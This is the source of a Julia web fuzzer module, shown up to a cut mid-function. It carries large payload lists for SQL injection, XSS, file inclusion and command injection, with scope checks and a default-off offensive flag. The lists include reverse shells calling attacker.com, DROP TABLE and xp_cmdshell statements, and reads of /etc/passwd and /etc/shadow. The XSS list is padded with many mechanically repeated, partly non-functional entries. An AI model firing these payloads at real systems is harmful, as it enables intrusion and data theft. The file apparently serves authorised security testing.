#!/usr/bin/env julia
# ============================================================================
# WebFuzzer.jl - Web Application Fuzzer for Vulnerability Discovery
# ============================================================================
#
# Automated web application testing for common vulnerabilities.
#
# Tests:
# - Directory/file brute forcing
# - SQL injection (SQLi)
# - Cross-site scripting (XSS)
# - Local file inclusion (LFI)
# - Command injection
#
# Features:
# - Async HTTP requests for speed
# - Response analysis for vulnerability detection
# - Configurable wordlists and payloads
# - False-positive filtering
#
# Usage:
#   include("legos/WebFuzzer.jl")
#   using .WebFuzzer
#
#   # Directory discovery
#   results = fuzz_directories("https://target.com", "/usr/share/wordlists/common.txt")
#
#   # SQL injection test
#   results = test_sqli("https://target.com/search", "q")
#
# ============================================================================

module WebFuzzer

using HTTP, JSON, URIs, Dates

# Use ScopeValidator from Main scope (loaded before this module)
import Main.ScopeValidator: validate_target, check_network_available

export fuzz_directories, test_sqli, test_xss, test_lfi, test_parameters
export FuzzResult, run_claw

struct FuzzResult
    url::String
    payload::String
    status_code::Int
    response_length::Int
    response_time_ms::Float64
    interesting::Bool
    finding_type::String
    evidence::String
end

# Common directory wordlist
const COMMON_PATHS = [
    "admin", "administrator", "adminpanel", "adm", "admincp", "controlpanel", "cp", "panel",
    "api", "api/v1", "api/v2", "rest", "graphql", "soap", "swagger", "openapi", "apidocs",
    "login", "signin", "auth", "authenticate", "oauth", "oauth2", "oidc", "saml",
    "register", "signup", "create", "account", "user", "users", "profile", "profiles",
    "dashboard", "home", "main", "index", "portal", "welcome", "start", "getting-started",
    "config", "configuration", "settings", "setup", "install", "installer", "wizard",
    "backup", "backups", "bak", "archive", "archives", "old", "legacy", "deprecated",
    "test", "testing", "dev", "devel", "development", "staging", "stage", "preview", "demo",
    "tmp", "temp", "temporary", "cache", "caches", "session", "sessions", "upload", "uploads",
    "download", "downloads", "file", "files", "doc", "docs", "document", "documents",
    "image", "images", "img", "imgs", "picture", "pictures", "photo", "photos", "media",
    "video", "videos", "movie", "movies", "audio", "sound", "music", "musics",
    "css", "js", "javascript", "script", "scripts", "style", "styles", "stylesheet", "stylesheets",
    "assets", "asset", "static", "public", "resources", "resource", "lib", "libs", "library", "libraries",
    "vendor", "vendors", "third-party", "external", "plugin", "plugins", "addon", "addons", "extension", "extensions",
    "theme", "themes", "template", "templates", "skin", "skins", "layout", "layouts",
    "font", "fonts", "icon", "icons", "favicon", "logo", "logos", "brand", "branding",
    "wp-admin", "wp-content", "wp-includes", "wordpress", "drupal", "joomla", "magento", "prestashop", "opencart",
    "phpmyadmin", "pma", "myadmin", "adminer", "dbadmin", "database", "sqladmin", "mysqladmin", "postgresql",
    "webmail", "mail", "email", "roundcube", "squirrelmail", "horde", "zimbra", "exchange", "owa", "outlook",
    "git", "svn", "cvs", "hg", "mercurial", "repo", "repository", "repositories", "source", "sources",
    ".git", ".svn", ".hg", ".bzr", ".env", ".env.local", ".env.development", ".env.production",
    ".htaccess", ".htpasswd", "web.config", "robots.txt", "sitemap.xml", "crossdomain.xml",
    "phpinfo", "phpinfo.php", "info.php", "i.php", "p.php", "test.php", "tests.php",
    "server-status", "server-info", "status", "health", "ping", "ready", "live", "alive",
    "metrics", "prometheus", "actuator", "healthcheck", "healthz", "readyz", "livez",
    ".well-known", ".well-known/security.txt", ".well-known/change-password", ".well-known/openid-configuration",
    "api-docs", "api-docs/swagger.json", "api-docs/openapi.json", "swagger.json", "openapi.json",
    "graphql", "graphiql", "playground", "altair", "voyager", "sandbox", "console", "explorer",
    "debug", "debugger", "trace", "profiling", "profile", "profiles", "blackfire", "tideways",
    "phpmyadmin", "pma", "myadmin", "adminer", "dbadmin", "sqladmin", "database", "db", "phpadmin",
    "cgi-bin", "scripts", "bin", "exec", "cgi", "fcgi", "fastcgi", "scgi", "uwsgi", "wsgi",
    "error", "errors", "log", "logs", "access", "access-log", "error-log", "debug-log", "audit", "audits",
    "trace", "traces", "core", "cores", "dump", "dumps", "crash", "crashes", "debug", "debugs",
    "ws", "websocket", "websockets", "socket", "sockets", "io", "socket.io", "sockjs", "wsdl",
    "feed", "feeds", "rss", "atom", "json", "xml", "yaml", "csv", "tsv", "api", "apis",
    "search", "find", "query", "lookup", "browse", "explorer", "navigator", "finder", "seeker",
    "sitemap", "sitemaps", "sitemap.xml", "sitemap.xml.gz", "sitemap_index.xml", "robots.txt",
    "humans.txt", "security.txt", "privacy.txt", "terms.txt", "license.txt", "changelog.txt",
    "README", "README.md", "readme.md", "README.txt", "readme.txt", "INSTALL", "INSTALL.md", "install.md",
    "CHANGELOG", "CHANGELOG.md", "changelog.md", "HISTORY", "HISTORY.md", "history.md", "NEWS", "NEWS.md", "news.md",
    "TODO", "TODO.md", "todo.md", "ROADMAP", "ROADMAP.md", "roadmap.md", "CONTRIBUTING", "CONTRIBUTING.md", "contributing.md",
    "LICENSE", "LICENSE.md", "license.md", "LICENSE.txt", "license.txt", "COPYING", "COPYING.md", "copying.md",
    "AUTHORS", "AUTHORS.md", "authors.md", "CONTRIBUTORS", "CONTRIBUTORS.md", "contributors.md", "MAINTAINERS", "MAINTAINERS.md", "maintainers.md",
    "CREDITS", "CREDITS.md", "credits.md", "THANKS", "THANKS.md", "thanks.md", "DONORS", "DONORS.md", "donors.md",
    "favicon.ico", "favicon.png", "favicon.jpg", "favicon.svg", "apple-touch-icon.png", "apple-touch-icon-precomposed.png",
    "mstile-150x150.png", "safari-pinned-tab.svg", "browserconfig.xml", "site.webmanifest", "manifest.json"
]

# SQL Injection payloads
const SQLI_PAYLOADS = [
    "'", "''", "' OR '1'='1", "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*",
    "' OR '1'='1'--", "' OR '1'='1'#", "' OR '1'='1'/*",
    "' OR 1=1", "' OR 1=1--", "' OR 1=1#", "' OR 1=1/*",
    "' OR 'x'='x", "' OR 'x'='x'--", "' OR 'x'='x'#", "' OR 'x'='x'/*",
    "') OR ('1'='1", "') OR ('1'='1'--", "') OR ('1'='1'#", "') OR ('1'='1'/*",
    "') OR '1'='1", "') OR '1'='1'--", "') OR '1'='1'#", "') OR '1'='1'/*",
    "1 AND 1=1", "1 AND 1=2", "1' AND 1=1--", "1' AND 1=2--",
    "1\" AND 1=1--", "1\" AND 1=2--", "1' AND '1'='1", "1' AND '1'='2",
    "1\" AND \"1\"=\"1", "1\" AND \"1\"=\"2", "1 AND sleep(5)", "1' AND sleep(5)--",
    "1' AND pg_sleep(5)--", "1; WAITFOR DELAY '0:0:5'--", "1 AND benchmark(5000000,MD5(1))",
    "1' AND benchmark(5000000,MD5(1))--", "1; SELECT * FROM users--",
    "1' UNION SELECT null--", "1' UNION SELECT null,null--", "1' UNION SELECT null,null,null--",
    "' UNION SELECT username,password FROM users--", "' OR 1=1 LIMIT 1--",
    "1' ORDER BY 1--", "1' ORDER BY 2--", "1' ORDER BY 3--", "1' ORDER BY 4--",
    "1' ORDER BY 5--", "1' ORDER BY 6--", "1' ORDER BY 7--", "1' ORDER BY 8--",
    "1' GROUP BY 1--", "1' GROUP BY 2--", "1' GROUP BY 3--", "1' GROUP BY 4--",
    "admin'--", "admin' #", "admin'/*", "admin' OR '1'='1", "admin' OR '1'='1'--",
    "admin' OR '1'='1'#", "admin' OR '1'='1'/*", "admin' AND 1=1--", "admin' AND 1=2--",
    "') or ('1'='1'", "') or ('1'='1'--", "') or ('1'='1'#", "') or ('1'='1'/*",
    "' AND 1=0 UNION SELECT 'admin', 'password'", "' AND 1=0 UNION SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055'",
    "1\"; DROP TABLE users--", "1'; DROP TABLE users--", "1; DROP TABLE users--",
    "1'; exec xp_cmdshell 'dir'--", "1'; exec xp_cmdshell 'net user'--",
    "1'; EXEC master..xp_cmdshell 'ping 10.0.0.1'--", "1' AND 1=CONVERT(int, 'test')--",
    "1' AND 1=CONVERT(int, @@version)--", "1' AND 1=CONVERT(int, (SELECT @@version))--",
    "1' AND 1=CONVERT(int, (SELECT db_name()))--", "1' AND 1=CONVERT(int, (SELECT user))--",
    "1' AND 1=CONVERT(int, (SELECT system_user))--", "1' AND 1=CONVERT(int, (SELECT host_name()))--"
]

# XSS payloads
const XSS_PAYLOADS = [
    "<script>alert('XSS')</script>", "<script>alert(1)</script>", "<script>prompt(1)</script>", "<script>confirm(1)</script>",
    "<script>alert(String.fromCharCode(88,83,83))</script>",
    "<img src=x onerror=alert('XSS')>", "<img src=x onerror=alert(1)>", "<img src=x onerror=prompt(1)>",
    "<img src=x onerror=confirm(1)>", "<img src=x onerror=eval('alert(1)')>",
    "<svg onload=alert('XSS')>", "<svg onload=alert(1)>", "<svg/onload=alert(1)>", "<svg onload=prompt(1)>",
    "<body onload=alert('XSS')>", "<body onload=alert(1)>", "<body onpageshow=alert(1)>",
    "<iframe src=javascript:alert('XSS')>", "<iframe src=javascript:alert(1)>",
    "<input onfocus=alert('XSS') autofocus>", "<input onfocus=alert(1) autofocus>",
    "<button onfocus=alert('XSS') autofocus>", "<button onfocus=alert(1) autofocus>",
    "<select onfocus=alert('XSS') autofocus>", "<textarea onfocus=alert('XSS') autofocus>",
    "<keygen onfocus=alert('XSS') autofocus>", "<video onfocus=alert('XSS') autofocus>",
    "<audio onfocus=alert('XSS') autofocus>", "<details ontoggle=alert('XSS')>",
    "<details open ontoggle=alert(1)>", "<marquee onstart=alert('XSS')>", "<marquee onstart=alert(1)>",
    "<meter onmouseover=alert('XSS')>1</meter>", "<progress onmouseover=alert('XSS') value=1 max=2>",
    "<isindex type=image src=1 onerror=alert('XSS')>", "<isindex type=image src=1 onerror=alert(1)>",
    "<object data=javascript:alert('XSS')>", "<object data=javascript:alert(1)>",
    "<embed src=javascript:alert('XSS')>", "<embed src=javascript:alert(1)>",
    "<form action=javascript:alert('XSS')><input type=submit>",
    "<form action=javascript:alert(1)><input type=submit>",
    "<form><button formaction=javascript:alert('XSS')>X</button></form>",
    "<form><button formaction=javascript:alert(1)>X</button></form>",
    "<math><mtext onmouseover=alert('XSS')>X</mtext></math>",
    "<a href=javascript:alert('XSS')>X</a>", "<a href=javascript:alert(1)>X</a>",
    "<a href='javascript:alert(1)'>X</a>", "<a href=javascript:eval('alert(1)')>X</a>",
    "<a href=JaVaScRiPt:alert(1)>X</a>", "<a href=javascript&colon;alert(1)>X</a>",
    "<a href=&#x6A;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;&#x3A;&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;>X</a>",
    "javascript:alert('XSS')", "javascript:alert(1)", "javascript:prompt(1)", "javascript:confirm(1)",
    "JaVaScRiPt:alert(1)", "javascript://%0aalert(1)", "javascript://%0d%0aalert(1)",
    "javascript:eval('alert(1)')", "javascript://alert(1)", "javascript://\nalert(1)",
    "' onclick=alert('XSS')>", "' onclick=alert(1)>", "' onmouseover=alert('XSS')>", "' onmouseover=alert(1)>",
    "' onmouseenter=alert('XSS')>", "' onmouseenter=alert(1)>", "' onmousemove=alert('XSS')>",
    "\"><script>alert('XSS')</script>", "\"><script>alert(1)</script>", "\"><img src=x onerror=alert('XSS')>",
    "'><script>alert('XSS')</script>", "'><script>alert(1)</script>", "'><img src=x onerror=alert('XSS')>",
    "\"><svg onload=alert('XSS')>", "\"><svg onload=alert(1)>", "'><svg onload=alert(1)>",
    "</script><script>alert('XSS')</script>", "</script><script>alert(1)</script>",
    "<scr ipt>alert('XSS')</scr ipt>", "<scr ipt>alert(1)</scr ipt>",
    "<script/xss src=\"http://xss.com/xss.js\"></script>",
    "<script/src=\"http://xss.com/xss.js\"></script>",
    "<scr ipt/src=\"http://xss.com/xss.js\"></scr ipt>",
    "<object data=\"http://xss.com/xss.html\"></object>",
    "<embed src=\"http://xss.com/xss.html\"></embed>",
    "<link rel=stylesheet href=javascript:alert('XSS')>", "<link rel=stylesheet href=javascript:alert(1)>",
    "<link rel=stylesheet href=javascript&colon;alert(1)>",
    "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert('XSS')\">",
    "<meta http-equiv=\"refresh\" content=\"0;url=javascript:alert(1)\">",
    "<table background=javascript:alert('XSS')>", "<table background=javascript:alert(1)>",
    "<td background=javascript:alert('XSS')>", "<td background=javascript:alert(1)>",
    "<th background=javascript:alert('XSS')>", "<th background=javascript:alert(1)>",
    "<div style=background-image:url(javascript:alert('XSS'))>", "<div style=background-image:url(javascript:alert(1))>",
    "<div style=\"width: expression(alert('XSS'))\">", "<div style=\"width: expression(alert(1))\">",
    "<style>@import 'javascript:alert(\"XSS\")';</style>", "<style>@import 'javascript:alert(1)';</style>",
    "<style>li {list-style-image:url(javascript:alert('XSS'));}</style>",
    "<style>li {list-style-image:url(javascript:alert(1));}</style>",
    "<frameset onload=alert('XSS')>", "<frameset onload=alert(1)>",
    "<frame src=javascript:alert('XSS')>", "<frame src=javascript:alert(1)>",
    "<base href=javascript:alert('XSS')//>", "<base href=javascript:alert(1)//>",
    "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
    "<![CDATA[<script>alert('XSS')</script>]]>", "<![CDATA[<script>alert(1)</script>]]>",
    "<script>window['al'+'ert'](1)</script>", "<script>window[\x61\x6c\x65\x72\x74](1)</script>",
    "<script>eval('al'+'ert(1)')</script>", "<script>setTimeout('alert(1)',0)</script>",
    "<script>setInterval('alert(1)',0)</script>", "<script>setImmediate('alert(1)')</script>",
    "<script>requestAnimationFrame('alert(1)')</script>", "<script>queueMicrotask('alert(1)')</script>",
    "<script>Promise.resolve().then('alert(1)')</script>", "<script>Promise.reject('alert(1)').catch()</script>",
    "<script>fetch('javascript:alert(1)')</script>", "<script>location='javascript:alert(1)'</script>",
    "<script>location.href='javascript:alert(1)'</script>", "<script>location.replace('javascript:alert(1)')</script>",
    "<script>location.assign('javascript:alert(1)')</script>", "<script>window.open('javascript:alert(1)')</script>",
    "<script>window.location='javascript:alert(1)'</script>", "<script>document.location='javascript:alert(1)'</script>",
    "<script>top.location='javascript:alert(1)'</script>", "<script>parent.location='javascript:alert(1)'</script>",
    "<script>self.location='javascript:alert(1)'</script>", "<script>this.location='javascript:alert(1)'</script>",
    "<script>frames[0].location='javascript:alert(1)'</script>", "<script>content.location='javascript:alert(1)'</script>",
    "<script>external.AddFavorite('javascript:alert(1)','XSS')</script>",
    "<script>document.write('<script>alert(1)</script>')</script>",
    "<script>document.writeln('<script>alert(1)</script>')</script>",
    "<script>document.open('javascript:alert(1)')</script>", "<script>document.domain='javascript:alert(1)'</script>",
    "<script>document.cookie='xss=<script>alert(1)</script>'</script>",
    "<script>document.lastModified='javascript:alert(1)'</script>",
    "<script>document.implementation.createHTMLDocument('javascript:alert(1)')</script>",
    "<script>document.createElement('script').src='javascript:alert(1)'</script>",
    "<script>document.createRange().createContextualFragment('<script>alert(1)</script>')</script>",
    "<script>document.execCommand('InsertHTML',false,'<script>alert(1)</script>')</script>",
    "<script>document.designMode='on';document.body.innerHTML='<script>alert(1)</script>'</script>",
    "<script>document.designMode='on';document.documentElement.innerHTML='<script>alert(1)</script>'</script>",
    "<script>document.querySelector('body').outerHTML='<script>alert(1)</script>'</script>",
    "<script>document.body.insertAdjacentHTML('beforebegin','<script>alert(1)</script>')</script>",
    "<script>document.body.insertAdjacentHTML('afterbegin','<script>alert(1)</script>')</script>",
    "<script>document.body.insertAdjacentHTML('beforeend','<script>alert(1)</script>')</script>",
    "<script>document.body.insertAdjacentHTML('afterend','<script>alert(1)</script>')</script>",
    "<script>document.documentElement.insertAdjacentHTML('beforebegin','<script>alert(1)</script>')</script>",
    "<script>document.documentElement.insertAdjacentHTML('afterbegin','<script>alert(1)</script>')</script>",
    "<script>document.documentElement.insertAdjacentHTML('beforeend','<script>alert(1)</script>')</script>",
    "<script>document.documentElement.insertAdjacentHTML('afterend','<script>alert(1)</script>')</script>",
    "<script>document.body.innerHTML+='<script>alert(1)</script>'</script>",
    "<script>document.body.outerHTML+='<script>alert(1)</script>'</script>",
    "<script>document.body.innerText+='<script>alert(1)</script>'</script>",
    "<script>document.body.outerText+='<script>alert(1)</script>'</script>",
    "<script>document.body.textContent+='<script>alert(1)</script>'</script>",
    "<script>document.body.innerHTML=unescape('%3Cscript%3Ealert(1)%3C/script%3E')</script>",
    "<script>document.body.innerHTML=decodeURI('%3Cscript%3Ealert(1)%3C%2Fscript%3E')</script>",
    "<script>document.body.innerHTML=decodeURIComponent('%3Cscript%3Ealert(1)%3C%2Fscript%3E')</script>",
    "<script>document.body.innerHTML=atob('PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==')</script>",
    "<script>document.body.innerHTML=String.fromCharCode(60,115,99,114,105,112,116,62,97,108,101,114,116,40,49,41,60,47,115,99,114,105,112,116,62)</script>",
    "<script>document.body.innerHTML='<script>alert(1)<%2Fscript>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>",
    "<script>document.body.innerHTML='<script>alert(1)</script%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E%3E>'</script>"
]

# LFI payloads
const LFI_PAYLOADS = [
    "../../../etc/passwd", "....//....//....//etc/passwd", "..%2f..%2f..%2fetc/passwd",
    "..%252f..%252f..%252fetc/passwd", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
    "/etc/passwd", "/etc/hosts", "/etc/shadow", "/etc/group",
    "../../windows/win.ini", "..\\..\\windows\\win.ini",
    "C:\\windows\\win.ini", "C:\\windows\\system32\\drivers\\etc\\hosts",
    "../../../../../../../../etc/passwd", "..\\..\\..\\..\\..\\..\\..\\..\\etc\\passwd",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "php://input", "data://text/plain,<?php phpinfo();?>",
    "expect://ls", "zip://archive.zip%23file.txt",
    "file:///etc/passwd", "file://C:/windows/win.ini",
    "/proc/self/environ", "/proc/self/cmdline", "/proc/self/status",
    "/var/log/apache/access.log", "/var/log/apache2/access.log",
    "/var/log/nginx/access.log", "/var/log/httpd/access.log",
    "/var/log/auth.log", "/var/log/secure", "/var/log/syslog",
    "../../../var/www/html/config.php", "../../../var/www/config.php",
    "../../../opt/lampp/htdocs/config.php", "../../../xampp/htdocs/config.php",
    "../../../Program Files/Apache Group/Apache/conf/httpd.conf",
    "../../../Program Files/Apache Software Foundation/Apache2.2/conf/httpd.conf",
    "../../../Program Files (x86)/Apache Software Foundation/Apache2.2/conf/httpd.conf"
]

# Command injection payloads
const CMDI_PAYLOADS = [
    "; id", "; whoami", "; pwd", "; ls -la", "; cat /etc/passwd",
    "| id", "| whoami", "| pwd", "| ls", "| cat /etc/passwd",
    "`id`", "`whoami`", "(id)", "(whoami)",
    "& id", "&& id", "|| id", ";id;", "|id|",
    ";nc -e /bin/sh attacker.com 4444", ";bash -i >& /dev/tcp/attacker.com/4444 0>&1",
    "';id;'", "';whoami;'", "'|id|'", "'|whoami|'",
    "\";id;\"", "\"|id|\"", "\"`id`\"",
    "\nid\n", "\nwhoami\n", "\n/bin/sh\n",
    "%3B id", "%7C id", "%60 id %60", "%24%28id%29",
    "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>"
]

"""
     fuzz_directories(base_url; wordlist, extensions, threads)

Brute force directories and files.
"""
function fuzz_directories(base_url::String; 
        wordlist::Vector{String}=COMMON_PATHS,
        extensions::Vector{String}=["", ".php", ".html", ".js", ".txt"],
        max_concurrent::Int=50)
    
    # SECURITY: Gate external fuzzing behind ITHERIS_DISABLE_OFFENSIVE flag
    offensive_disabled = lowercase(get(ENV, "ITHERIS_DISABLE_OFFENSIVE", "true")) in ["1", "true", "yes"]
    if offensive_disabled
        @info "[WebFuzzer] Offensive modules disabled (ITHERIS_DISABLE_OFFENSIVE is set) - returning empty results"
        return FuzzResult[]
    end

    results = FuzzResult[]
    
    println("[*] Fuzzing directories on: $base_url")
    println("  [+] Wordlist: $(length(wordlist)) entries")
    println("  [+] Extensions: $(length(extensions)) variants")
    
    # Ensure base_url has no trailing slash
    base = rstrip(base_url, '/')
    
    # Build test URLs
    test_urls = String[]
    for path in wordlist
        for ext in extensions
            push!(test_urls, "$base/$path$ext")
        end
    end
    
    println("  [+] Total URLs to test: $(length(test_urls))")
    
    # Test in chunks
    for chunk in Iterators.partition(test_urls, max_concurrent)
        tasks = map(chunk) do url
            @async test_url_probe(url)
        end
        
        chunk_results = fetch.(tasks)
        for r in chunk_results
            if r.interesting
                push!(results, r)
                println("  [$(r.status_code)] $(r.url) ($(r.response_length) bytes)")
            end
        end
    end
    
    println("[*] Found $(length(results)) interesting paths")
    return results
end

"""
     test_sqli(url, param)

Test for SQL injection vulnerabilities.
"""
function test_sqli(base_url::String, param::String; timeout::Int=10)
    # SECURITY: Gate external fuzzing behind ITHERIS_DISABLE_OFFENSIVE flag
    offensive_disabled = lowercase(get(ENV, "ITHERIS_DISABLE_OFFENSIVE", "true")) in ["1", "true", "yes"]
    if offensive_disabled
        @info "[WebFuzzer] Offensive modules disabled (ITHERIS_DISABLE_OFFENSIVE is set) - skipping SQLi tests"
        return FuzzResult[]
    end

    results = FuzzResult[]
    
    println("[*] Testing SQL injection on: $base_url (param: $param)")
    
    for payload in SQLI_PAYLOADS[1:min(20, end)]  # Test first 20 payloads
        test_url = build_test_url(base_url, param, payload)
        
        # Validate scope before making request
        host = _extract_host_from_url(test_url)
        result = validate_target(host)
        if !result.allowed
            continue  # Skip blocked targets
        end
        
        try
            t0 = time()
            resp = HTTP.get(test_url, readtimeout=timeout, status_exception=false)
            elapsed = (time() - t0) * 1000
            
            body = String(resp.body)
            
            # Check for SQL errors
            indicators = [
                r"sql syntax", r"mysql_fetch", r"ORA-[0-9]+", r"PostgreSQL",
                r"SQLite", r"Microsoft SQL Server", r"ODBC SQL Server",
                r"SQLServer JDBC", r"error in your SQL", r"Warning: mysql",
                r"Unclosed quotation mark", r"quoted string not properly terminated"
            ]
            
            found_indicator = any(ind -> occursin(ind, lowercase(body)), indicators)
            
            if found_indicator || resp.status == 500
                result = FuzzResult(
                    test_url, payload, resp.status, length(body), elapsed,
                    true, "potential_sqli", body[1:min(200, end)]
                )
                push!(results, result)
                println("  [!] Potential SQLi: $param = $(payload[1:min(30, end)])")
            end
            
        catch e
        end
    end
    
    return results
end

"""
     test_xss(url, param)

Test for reflected XSS vulnerabilities.
"""
function test_xss(base_url::String, param::String; timeout::Int=10)
    # SECURITY: Gate external fuzzing behind ITHERIS_DISABLE_OFFENSIVE flag
    offensive_disabled = lowercase(get(ENV, "ITHERIS_DISABLE_OFFENSIVE", "true")) in ["1", "true", "yes"]
    if offensive_disabled
        @info "[WebFuzzer] Offensive modules disabled (ITHERIS_DISABLE_OFFENSIVE is set) - skipping XSS tests"
        return FuzzResult[]
    end

    results = FuzzResult[]
    
    println("[*] Testing XSS on: $base_url (param: $param)")
    
    test_payloads = XSS_PAYLOADS[1:min(15, end)]  # Test first 15 payloads
    
    for payload in test_payloads
        test_url = build_test_url(base_url, param, payload)
        
        # Validate scope before making request
        host = _extract_host_from_url(test_url)
        result = validate_target(host)
        if !result.allowed
            continue  # Skip blocked targets
        end
        
        try
            t0 = time()
            resp = HTTP.get(test_url, readtimeout=timeout, status_exception=false)
            elapsed = (time() - t0) * 1000
            
            body = String(resp.body)
            
            # Check if payload is reflected
            reflected = occursin(payload, body) || 
                       occursin(replace(payload, "'" => ""), body) ||
                       occursin(replace(payload, "<script>" => ""), body)
            
            if reflected && resp.status == 200
                result = FuzzResult(
                    test_url, payload, resp.status, length(body), elapsed,
                    true, "reflected_xss", "Payload reflected in response"
                )
                push!(results, result)
                println("  [!] Reflected XSS: $param")
                break  # Found one, move to next param
            end
            
        catch e
        end
    end
    
    return results
end

"""
     test_lfi(url, param)

Test for Local File Inclusion vulnerabilities.
"""
function test_lfi(base_url::String, param::String; timeout::Int=10)
    # SECURITY: Gate external fuzzing behind ITHERIS_DISABLE_OFFENSIVE flag
    offensive_disabled = lowercase(get(ENV, "ITHERIS_DISABLE_OFFENSIVE", "true")) in ["1", "true", "yes"]
    if offensive_disabled
        @info "[WebFuzzer] Offensive modules disabled (ITHERIS_DISABLE_OFFENSIVE is set) - skipping LFI tests"
        return FuzzResult[]
    end

    results = FuzzResult[]
    
    println("[*] Testing LFI on: $base_url (param: $param)")
    
    for payload in LFI_PAYLOADS[1:min(10, end)]
        test_url = build_test_url(base_url, param, payload)
        
        # Validate scope before making request
        host = _extract_host_from_url(test_url)
        result = validate_target(host)
        if !result.allowed
            continue  # Skip blocked targets
        end
        
        try
            t0 = time()
            resp = HTTP.get(test_url, readtimeout=timeout, status_exception=false)
            elapsed = (time() - t0) * 1000
            
            body = String(resp.body)
            
            # Check for LFI indicators
            indicators = [
                "root:", "daemon:", "bin:", "sys:", "nobody:",  # /etc/passwd
                "[boot loader]", "[fonts]", "[extensions]",  # win.ini
                "<?php", "<?=", "<? "  # PHP source
            ]
            
            found_indicator = any(ind -> occursin(ind, body), indicators)
            
            if found_indicator
                result = FuzzResult(
                    test_url, payload, resp.status, length(body), elapsed,
                    true, "potential_lfi", body[1:min(100, end)]
                )
                push!(results, result)
                println("  [!] Potential LFI: $param")
                break
            end
            
        catch e
        end
    end
    
    return results
end

"""
    test_parameters(url, params; tests)

Test multiple parameters for various vulnerabilities.
"""
function test_parameters(base_url::String, params::Vector{String};
        tests::Vector{String}=["sqli", "xss", "lfi"])
    
    all_results = FuzzResult[]
    
    for param in params
        println("\n[*] Testing parameter: $param")
        
        if "sqli" in tests
            sqli_results = test_sqli(base_url, param)
            append!(all_results, sqli_results)
        end
        
        if "xss" in tests
            xss_results = test_xss(base_url, param)
            append!(all_results, xss_results)
        end
        
        if "lfi" in tests
            lfi_results = test_lfi(base_url, param)
            append!(all_results, lfi_results)
        end
    end
    
    return all_results
end

# Internal helper functions
function _extract_host_from_url(url::String)::String
    try
        parsed = URIs.parseURI(url)
        return parsed.host
    catch
        # Fallback: extract host manually
        m = match(r"^https?://([^/:]+)", url)
        return m !== nothing ? m.captures[1] : url
    end
end

function test_url_probe(url::String)::FuzzResult
    # Validate target scope before making request
    host = _extract_host_from_url(url)
    result = validate_target(host)
